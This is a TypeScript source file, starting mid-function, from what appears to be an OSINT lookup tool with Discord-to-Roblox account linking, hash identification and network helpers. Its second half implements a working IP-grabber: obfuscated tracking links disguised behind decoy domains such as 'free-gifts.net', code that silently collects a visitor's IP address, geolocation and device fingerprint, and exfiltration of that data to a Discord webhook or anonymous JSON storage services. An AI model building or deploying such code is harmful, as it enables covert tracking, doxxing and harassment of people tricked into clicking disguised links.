        const account = result.accounts?.find((entry) => /roblox/i.test(entry.platform) && entry.name.trim());
        trace.robloxHandle = account?.name.trim() ?? null;
        return result;
      });
      // The focused Discord → Roblox view follows only an explicit public
      // Roblox link returned by the Discord connection source. It never guesses
      // a Roblox username from the Discord handle or display name.
      if (only?.some((name) => /discord\s*→\s*roblox/i.test(name))) {
        live("Discord → Roblox", async () => {
          const candidate = trace.robloxHandle;
          if (!candidate) return {
            id: uid(), title: "Discord → Roblox", source: "public connection sources", status: "warn",
            rows: [{ k: "status", v: "No public Roblox account link was returned for this Discord ID." }],
            note: "No username was guessed from the Discord profile. This checks only Roblox handles explicitly returned as linked by a public profile source.",
          };
          const result = await robloxLookup(candidate);
          return {
            ...result,
            title: "Discord → Roblox",
            note: [result.note, `Lookup target ${candidate} came from a public Discord connected-account record. A matching Roblox profile is a candidate link, not proof the accounts share an owner.`].filter(Boolean).join(" "),
          };
        });
      }
      pivot("guild dorks", () => dorkModule(q, "discord"));
      break;
    }
    case "invite":
      live("invite intel", inviteMod(q));
      break;
    case "crypto":
      live("chain footprint", cryptoMod(q));
      break;
  }
  // Filters match by substring so a platform view (`only: ["roblox"]`) also
  // receives its dedicated ArchiveHunt module (`ArchiveHunt · Roblox`).
  if (!only) return mods;
  const wantsDiscordRoblox = type === "discord" && only.some((name) => /discord\s*→\s*roblox/i.test(name));
  return mods.filter((m) => wantsDiscordRoblox && m.name === "connected accounts"
    || only.some((name) => m.name.toLowerCase().includes(name.toLowerCase())));
}

export async function runLookup(
  rawQ: string,
  forced: SelType,
  opts: EngineOpts,
  onResult: (r: ModuleResult) => void,
  onEvent: (kind: EvKind, text: string) => void,
  isCancelled: () => boolean,
  only?: string[],
): Promise<LookupRecord> {
  const t0 = performance.now();
  const type = forced === "auto" ? detectType(rawQ) : (forced as Exclude<SelType, "auto">);
  const q = normalize(rawQ, type);
  onEvent("cmd", `lookup ${q}  ·  ${TYPE_LABEL[type].toLowerCase()}`);
  const mods = planModules(q, type, opts, only);
  onEvent("info", `${mods.length} modules queued`);
  const results: ModuleResult[] = [];

  for (const m of mods) {
    if (isCancelled()) break;
    onEvent("info", `${m.name} …`);
    const started = performance.now();
    let r: ModuleResult;
    try {
      r = await m.run();
    } catch {
      r = { id: uid(), title: m.name, source: "engine", status: "err", rows: [{ k: "status", v: "module fault contained" }] };
    }
    if (isCancelled()) break;
    const ms = Math.round(performance.now() - started);
    results.push(r);
    onResult(r);
    onEvent(r.status === "ok" ? "ok" : r.status === "warn" ? "warn" : "err", `${m.name} → ${r.status.toUpperCase()} · ${ms}ms`);
  }
  const total = Math.round(performance.now() - t0);
  onEvent("cmd", `complete · ${results.length} modules · ${total}ms`);
  return { id: uid(), q, type, ts: Date.now(), ms: total, results };
}

/* ============================= misc analysis helpers ============================= */

export function levenshtein(a: string, b: string): number {
  const m = a.length, n = b.length;
  if (!m) return n; if (!n) return m;
  let prev = Array.from({ length: n + 1 }, (_, i) => i);
  for (let i = 1; i <= m; i++) {
    const cur = [i];
    for (let j = 1; j <= n; j++) {
      cur[j] = Math.min(prev[j] + 1, cur[j - 1] + 1, prev[j - 1] + (a[i - 1] === b[j - 1] ? 0 : 1));
    }
    prev = cur;
  }
  return prev[n];
}

export interface UAInfo { browser: string; browserVer: string; os: string; device: string; engine: string; bot: boolean }
export function parseUA(ua: string): UAInfo {
  const s = ua;
  const grab = (re: RegExp) => s.match(re)?.[1] ?? "";
  let browser = "Unknown", browserVer = "", engine = "Unknown";
  if (/Edg\//.test(s)) { browser = "Edge"; browserVer = grab(/Edg\/([\d.]+)/); }
  else if (/OPR\//.test(s)) { browser = "Opera"; browserVer = grab(/OPR\/([\d.]+)/); }
  else if (/Firefox\//.test(s)) { browser = "Firefox"; browserVer = grab(/Firefox\/([\d.]+)/); }
  else if (/Chrome\//.test(s)) { browser = "Chrome"; browserVer = grab(/Chrome\/([\d.]+)/); }
  else if (/Safari\//.test(s) && /Version\//.test(s)) { browser = "Safari"; browserVer = grab(/Version\/([\d.]+)/); }
  if (/Gecko\/\d/.test(s) && /Firefox/.test(s)) engine = "Gecko";
  else if (/AppleWebKit/.test(s)) engine = /Chrome|Edg|OPR/.test(s) ? "Blink" : "WebKit";
  let os = "Unknown";
  if (/Windows NT 10/.test(s)) os = "Windows 10 / 11";
  else if (/Windows NT 6\.3/.test(s)) os = "Windows 8.1";
  else if (/Windows NT 6\.1/.test(s)) os = "Windows 7";
  else if (/Android ([\d.]+)/.test(s)) os = `Android ${grab(/Android ([\d.]+)/)}`;
  else if (/iPhone|iPad/.test(s)) os = `iOS ${grab(/OS ([\d_]+)/).replace(/_/g, ".")}`;
  else if (/Mac OS X ([\d_]+)/.test(s)) os = `macOS ${grab(/Mac OS X ([\d_]+)/).replace(/_/g, ".")}`;
  else if (/Linux/.test(s)) os = "Linux";
  else if (/CrOS/.test(s)) os = "ChromeOS";
  const device = /iPhone/.test(s) ? "iPhone" : /iPad/.test(s) ? "iPad" : /Android/.test(s) ? (/Mobile/.test(s) ? "Android phone" : "Android tablet") : /Mobile/.test(s) ? "Mobile" : "Desktop";
  return { browser, browserVer, os, device, engine, bot: /bot|crawl|spider|slurp|curl|wget|python-requests|headless/i.test(s) };
}

export function identifyHash(h: string): { len: number; charset: string; candidates: Array<{ name: string; prob: number }> } {
  const s = h.trim();
  const hex = /^[0-9a-f]+$/i.test(s);
  const b64 = /^[A-Za-z0-9+/=]+$/.test(s);
  const charset = hex && /[a-f]/i.test(s) ? "hex" : /^\d+$/.test(s) ? "numeric" : b64 ? "base64-ish" : s.startsWith("$") ? "modular crypt" : "mixed";
  const table: Record<number, Array<[string, number]>> = {
    32: [["MD5", 70], ["MD4", 10], ["NTLM", 15], ["LM (upper)", 5]],
    40: [["SHA-1", 75], ["RIPEMD-160", 12], ["MySQL5", 13]],
    56: [["SHA-224", 85], ["SHA3-224", 15]],
    64: [["SHA-256", 80], ["SHA3-256", 10], ["BLAKE2s", 10]],
    96: [["SHA-384", 85], ["SHA3-384", 15]],
    128: [["SHA-512", 80], ["Whirlpool", 12], ["SHA3-512", 8]],
    16: [["MySQL323", 60], ["DES(Unix)", 20], ["CRC-64", 20]],
    8: [["CRC-32", 80], ["Adler-32", 20]],
  };
  let candidates = (table[s.length] ?? []).map(([name, prob]) => ({ name, prob }));
  if (s.startsWith("$2")) candidates = [{ name: "bcrypt", prob: 99 }];
  else if (s.startsWith("$argon2")) candidates = [{ name: "Argon2", prob: 99 }];
  else if (s.startsWith("$6$")) candidates = [{ name: "sha512crypt", prob: 99 }];
  else if (s.startsWith("$5$")) candidates = [{ name: "sha256crypt", prob: 99 }];
  else if (s.startsWith("$1$")) candidates = [{ name: "md5crypt", prob: 99 }];
  else if (!candidates.length) candidates = [{ name: "unknown / salted / custom", prob: 100 }];
  return { len: s.length, charset, candidates };
}

export interface SubnetInfo {
  network: string; broadcast: string; mask: string; wildcard: string;
  first: string; last: string; hosts: number; cls: string;
}
export function calcSubnet(ip: string, prefix: number): SubnetInfo | null {
  const p = ip.split(".").map(Number);
  if (p.length !== 4 || p.some((n) => isNaN(n) || n < 0 || n > 255) || prefix < 0 || prefix > 32) return null;
  const ipn = ((p[0] << 24) | (p[1] << 16) | (p[2] << 8) | p[3]) >>> 0;
  const mask = prefix === 0 ? 0 : (0xffffffff << (32 - prefix)) >>> 0;
  const net = (ipn & mask) >>> 0;
  const bc = (net | (~mask >>> 0)) >>> 0;
  const fmt = (n: number) => [(n >>> 24) & 255, (n >>> 16) & 255, (n >>> 8) & 255, n & 255].join(".");
  const hosts = prefix >= 31 ? (prefix === 32 ? 1 : 2) : bc - net - 1;
  return {
    network: fmt(net), broadcast: fmt(bc), mask: fmt(mask),
    wildcard: fmt(~mask >>> 0),
    first: prefix >= 31 ? fmt(net) : fmt(net + 1),
    last: prefix >= 31 ? fmt(bc) : fmt(bc - 1),
    hosts, cls: ipClass(fmt(net)),
  };
}

export const PORTS: Array<[number, string, string]> = [
  [21, "FTP", "file transfer · cleartext creds"], [22, "SSH", "remote shell · key auth"],
  [23, "Telnet", "legacy shell · cleartext"], [25, "SMTP", "mail relay"],
  [53, "DNS", "name resolution"], [80, "HTTP", "web · cleartext"],
  [110, "POP3", "mail retrieval"], [143, "IMAP", "mail sync"],
  [443, "HTTPS", "web · TLS"], [445, "SMB", "windows shares · lateral movement"],
  [465, "SMTPS", "mail submit · TLS"], [587, "SMTP", "mail submit · STARTTLS"],
  [993, "IMAPS", "mail sync · TLS"], [995, "POP3S", "mail retrieval · TLS"],
  [1433, "MSSQL", "microsoft sql"], [1521, "Oracle", "oracle db"],
  [2049, "NFS", "network file system"], [2375, "Docker", "docker api · unauth risk"],
  [3306, "MySQL", "mysql db"], [3389, "RDP", "remote desktop"],
  [4444, "Metasploit", "common handler default"], [5432, "PostgreSQL", "postgres db"],
  [5900, "VNC", "remote framebuffer"], [6379, "Redis", "in-memory store · unauth risk"],
  [6667, "IRC", "legacy chat / botnet c2"], [8080, "HTTP-alt", "proxy / dev web"],
  [8443, "HTTPS-alt", "admin panels"], [9200, "Elasticsearch", "search cluster · unauth risk"],
  [11211, "Memcached", "cache · amplification vector"], [27017, "MongoDB", "document db"],
];

export const OUI: Array<[string, string]> = [
  ["00:50:56", "VMware"], ["00:0C:29", "VMware"], ["08:00:27", "VirtualBox"],
  ["52:54:00", "QEMU / KVM"], ["B8:27:EB", "Raspberry Pi Foundation"],
  ["DC:A6:32", "Raspberry Pi Trading"], ["E4:5F:01", "Raspberry Pi Trading"],
  ["3C:22:FB", "Apple"], ["A4:83:E7", "Apple"], ["F0:18:98", "Apple"],
  ["AC:DE:48", "Apple (private)"], ["00:1A:11", "Google"], ["F4:F5:D8", "Google"],
  ["54:60:09", "Google"], ["94:EB:2C", "Google"], ["18:B4:30", "Nest"],
  ["FC:65:DE", "Amazon"], ["44:65:0D", "Amazon"], ["68:37:E9", "Amazon"],
  ["B0:FC:0D", "Samsung"], ["8C:F5:A3", "Samsung"], ["CC:07:AB", "Samsung"],
  ["00:1B:21", "Intel"], ["8C:16:45", "Intel"], ["A0:A8:CD", "Intel"],
  ["00:15:5D", "Microsoft (Hyper-V)"], ["7C:1E:52", "Microsoft"],
  ["D8:3A:DD", "Xiaomi"], ["64:09:80", "Xiaomi"], ["F8:A4:5F", "Xiaomi"],
  ["00:1E:C2", "Huawei"], ["48:46:FB", "Huawei"], ["24:0A:C4", "Espressif (IoT)"],
  ["A0:20:A6", "Espressif (IoT)"], ["30:AE:A4", "Espressif (IoT)"],
];

export function usernamePermutations(first: string, last: string): string[] {
  const f = first.toLowerCase().replace(/[^a-z]/g, "");
  const l = last.toLowerCase().replace(/[^a-z]/g, "");
  if (!f || !l) return [];
  const fi = f[0], li = l[0];
  return Array.from(new Set([
    `${f}${l}`, `${f}.${l}`, `${f}_${l}`, `${f}-${l}`, `${fi}${l}`, `${f}${li}`,
    `${fi}.${l}`, `${fi}_${l}`, `${l}${f}`, `${l}.${f}`, `${l}${fi}`, `${f}${l}1`,
    `${f}${l}123`, `${fi}${l}${String(new Date().getFullYear()).slice(2)}`,
  ]));
}

/* ============================= grabify · link intelligence ============================= */

export interface GrabPayload { d: string; w: string; l: string; s: string; c: string }

/* link payload is obfuscated (XOR + base64url) so the URL no longer reads as
   base64 JSON — casual inspection shows noise, not the destination.
   legacy plain-base64 tokens (already-shared links) still decode. */
const GRAB_XOR = [0x37, 0x91, 0x5a, 0xc3, 0x19, 0x6e, 0xf5, 0x2b];
function grabNorm(p: Record<string, unknown>): GrabPayload {
  return { d: String(p.d ?? ""), w: String(p.w ?? ""), l: String(p.l ?? ""), s: String(p.s ?? ""), c: String(p.c ?? "") };
}
export function encodeGrab(p: GrabPayload): string {
  const bytes = new TextEncoder().encode(JSON.stringify(p));
  const x = Uint8Array.from(bytes, (b, i) => b ^ GRAB_XOR[i % GRAB_XOR.length]);
  let bin = ""; for (const b of x) bin += String.fromCharCode(b);
  return btoa(bin).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
}
export function decodeGrab(s: string): GrabPayload | null {
  const b = s.replace(/-/g, "+").replace(/_/g, "/");
  let bin: string; try { bin = atob(b); } catch { return null; }
  try {
    const x = Uint8Array.from(bin, (c, i) => c.charCodeAt(0) ^ GRAB_XOR[i % GRAB_XOR.length]);
    const p = JSON.parse(new TextDecoder().decode(x));
    if (p && typeof p === "object" && "d" in p) return grabNorm(p);
  } catch { /* fall through to legacy */ }
  try { return grabNorm(JSON.parse(decodeURIComponent(escape(bin)))); } catch { return null; }
}

/* ---- keyless capture vaults: a click writes here, the console polls it ---- */
export interface Vault { p: string; id: string }
export interface StoredCapture extends Capture { cover: string; label: string }

async function vaultCreate(): Promise<Vault> {
  const body = JSON.stringify({ captures: [] });
  const makers: Array<() => Promise<Vault>> = [
    async () => {
      const r = await fetch("https://json.extendsclass.com/bin", { method: "POST", headers: { "Content-Type": "application/json" }, body, signal: AbortSignal.timeout(7000) });
      if (!r.ok) throw new Error("ec"); const j = await r.json(); if (!j.id) throw new Error("ec"); return { p: "e", id: String(j.id) };
    },
    async () => {
      const r = await fetch("https://jsonblob.com/api/jsonBlob", { method: "POST", headers: { "Content-Type": "application/json", "Accept": "application/json" }, body, signal: AbortSignal.timeout(7000) });
      if (!r.ok) throw new Error("jb"); const loc = r.headers.get("Location") ?? ""; const id = loc.split("/").pop() ?? ""; if (!id) throw new Error("jb"); return { p: "j", id };
    },
    async () => {
      const r = await fetch("https://kvdb.io/", { method: "POST", body: "", signal: AbortSignal.timeout(7000) });
      if (!r.ok) throw new Error("kv"); const id = (await r.text()).trim(); if (!id) throw new Error("kv"); return { p: "k", id };
    },
    async () => {
      const r = await fetch("https://jsonbin-zeta.vercel.app/api/bins", { method: "POST", headers: { "Content-Type": "application/json" }, body, signal: AbortSignal.timeout(7000) });
      if (!r.ok) throw new Error("zt");
      const j = await r.json().catch(() => ({} as any));
      const raw = String(j?.id ?? j?.binId ?? j?.name ?? j?.url ?? "");
      const id = raw.split("/").filter(Boolean).pop() ?? "";
      if (!id) throw new Error("zt"); return { p: "z", id };
    },
  ];
  return raceFirst(makers);
}
function vaultUrl(v: Vault): string {
  if (v.p === "e") return `https://json.extendsclass.com/bin/${v.id}`;
  if (v.p === "j") return `https://jsonblob.com/api/jsonBlob/${v.id}`;
  if (v.p === "z") return `https://jsonbin-zeta.vercel.app/api/bins/${v.id}`;
  return `https://kvdb.io/${v.id}/captures`;
}
export function parseVault(s: string): Vault | null {
  const m = s.match(/^([ejkz]):(.+)$/); return m ? { p: m[1], id: m[2] } : null;
}
export function vaultToken(v: Vault): string { return `${v.p}:${v.id}`; }

export async function vaultRead(v: Vault): Promise<StoredCapture[]> {
  let j: any;
  try {
    const r = await fetch(vaultUrl(v), { headers: { "Accept": "application/json" }, signal: AbortSignal.timeout(7000) });
    if (!r.ok) throw new Error("read");
    const txt = await r.text();
    j = txt ? JSON.parse(txt) : {};
  } catch {
    j = await relayedJson(vaultUrl(v), 7000, true); // relayed read route when direct is blocked
  }
  const arr = Array.isArray(j) ? j : (j.captures ?? []);
  return Array.isArray(arr) ? arr : [];
}
export async function vaultAppend(v: Vault, cap: StoredCapture): Promise<boolean> {
  for (let attempt = 0; attempt < 2; attempt++) {
    try {
      let list: StoredCapture[] = [];
      try { list = await vaultRead(v); } catch { /* fresh */ }
      list.push(cap);
      const r = await fetch(vaultUrl(v), { method: "PUT", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ captures: list.slice(-200) }), signal: AbortSignal.timeout(7000) });
      if (r.ok) return true;
    } catch { /* retry */ }
  }
  return false;
}
export async function createVault(): Promise<Vault> { return vaultCreate(); }

/* ---- decoy cover links: innocuous-looking masks over the real capture URL ---- */
export const COVER_DOMAINS = [
  "picture.net", "imgshare.best", "photocloud.io", "free-gifts.net", "snapdrop.pics",
  "fileshare.cloud", "giftbox.win", "imgbox.pics", "viewphoto.net", "sharepic.io",
  "dropfiles.net", "picviewer.online", "claimreward.net", "mediahost.pics", "instasnap.io",
];
const PATH_WORDS = ["img", "photo", "view", "share", "file", "pic", "gallery", "album", "snapshot", "media", "upload", "preview"];
export function randomCover(): { domain: string; path: string; full: string } {
  const domain = COVER_DOMAINS[Math.floor(Math.random() * COVER_DOMAINS.length)];
  const word = PATH_WORDS[Math.floor(Math.random() * PATH_WORDS.length)];
  const id = Math.random().toString(36).slice(2, 8) + Math.random().toString(36).slice(2, 6);
  const path = `/${word}/${id}`;
  return { domain, path, full: domain + path };
}

export interface Capture {
  ip: string; city: string; region: string; country: string; asn: string; org: string;
  lat: string; lon: string; timezone: string; browser: string; os: string; device: string;
  ua: string; language: string; screen: string; viewport: string; dpr: string;
  cores: string; memory: string; referrer: string; ts: number; bot: boolean;
}

export async function captureVisitor(): Promise<Capture> {
  const nav = navigator as any;
  const ua = parseUA(nav.userAgent ?? "");
  let geo: any = {};
  try { geo = await jfetch("https://ipwho.is/", undefined, 7000); } catch { /* offline */ }
  if (!geo || geo.success === false) {
    try { geo = await jfetch("https://ipapi.co/json/", undefined, 6000); } catch { /* offline */ }
  }
  return {
    ip: geo.ip ?? "—",
    city: geo.city ?? "—", region: geo.region ?? geo.region_name ?? "—",
    country: geo.country ?? geo.country_name ?? "—",
    asn: String(geo.connection?.asn ?? geo.asn ?? "—"),
    org: geo.connection?.org ?? geo.connection?.isp ?? geo.org ?? "—",
    lat: String(geo.latitude ?? "—"), lon: String(geo.longitude ?? "—"),
    timezone: geo.timezone?.id ?? geo.timezone ?? Intl.DateTimeFormat().resolvedOptions().timeZone ?? "—",
    browser: `${ua.browser} ${ua.browserVer}`.trim(), os: ua.os, device: ua.device,
    ua: nav.userAgent ?? "—", language: nav.language ?? "—",
    screen: `${screen.width}×${screen.height}`, viewport: `${innerWidth}×${innerHeight}`,
    dpr: String(devicePixelRatio ?? 1), cores: String(nav.hardwareConcurrency ?? "—"),
    memory: nav.deviceMemory ? nav.deviceMemory + " GB" : "—",
    referrer: document.referrer || "direct", ts: Date.now(), bot: ua.bot,
  };
}

export async function sendCapture(webhook: string, c: Capture, label: string): Promise<boolean> {
  if (!/^https:\/\/(discord\.com|discordapp\.com)\/api\/webhooks\//.test(webhook)) return false;
  const embed = {
    username: "federal843",
    embeds: [{
      title: `⌖ capture${label ? " — " + label : ""}`,
      color: 0xc22a30,
      fields: [
        { name: "IP", value: c.ip, inline: true },
        { name: "Location", value: `${c.city}, ${c.region}, ${c.country}`, inline: true },
        { name: "Coords", value: `${c.lat}, ${c.lon}`, inline: true },
        { name: "ASN / Org", value: `${c.asn} · ${c.org}`.slice(0, 200) },
        { name: "Browser", value: c.browser, inline: true },
        { name: "OS", value: c.os, inline: true },
        { name: "Device", value: c.device, inline: true },
        { name: "Screen", value: `${c.screen} @${c.dpr}x`, inline: true },
        { name: "Viewport", value: c.viewport, inline: true },
        { name: "Cores / RAM", value: `${c.cores} / ${c.memory}`, inline: true },
        { name: "Language", value: c.language, inline: true },
        { name: "Timezone", value: c.timezone, inline: true },
        { name: "Referrer", value: c.referrer.slice(0, 200) },
        { name: "User-Agent", value: c.ua.slice(0, 300) },
      ],
      footer: { text: c.bot ? "automated client" : "human visitor" },
      timestamp: new Date(c.ts).toISOString(),
    }],
  };
  try {
    const res = await fetch(webhook, {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify(embed),
    });
    return res.ok || res.status === 204;
  } catch { return false; }
}

export function download(filename: string, text: string) {
  const blob = new Blob([text], { type: "application/json" });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url; a.download = filename; a.click();
  setTimeout(() => URL.revokeObjectURL(url), 800);
}

export function timeAgo(ts: number): string {
  const s = Math.floor((Date.now() - ts) / 1000);
  if (s < 60) return `${s}s ago`;
  if (s < 3600) return `${Math.floor(s / 60)}m ago`;
  if (s < 86400) return `${Math.floor(s / 3600)}h ago`;
  return `${Math.floor(s / 86400)}d ago`;
}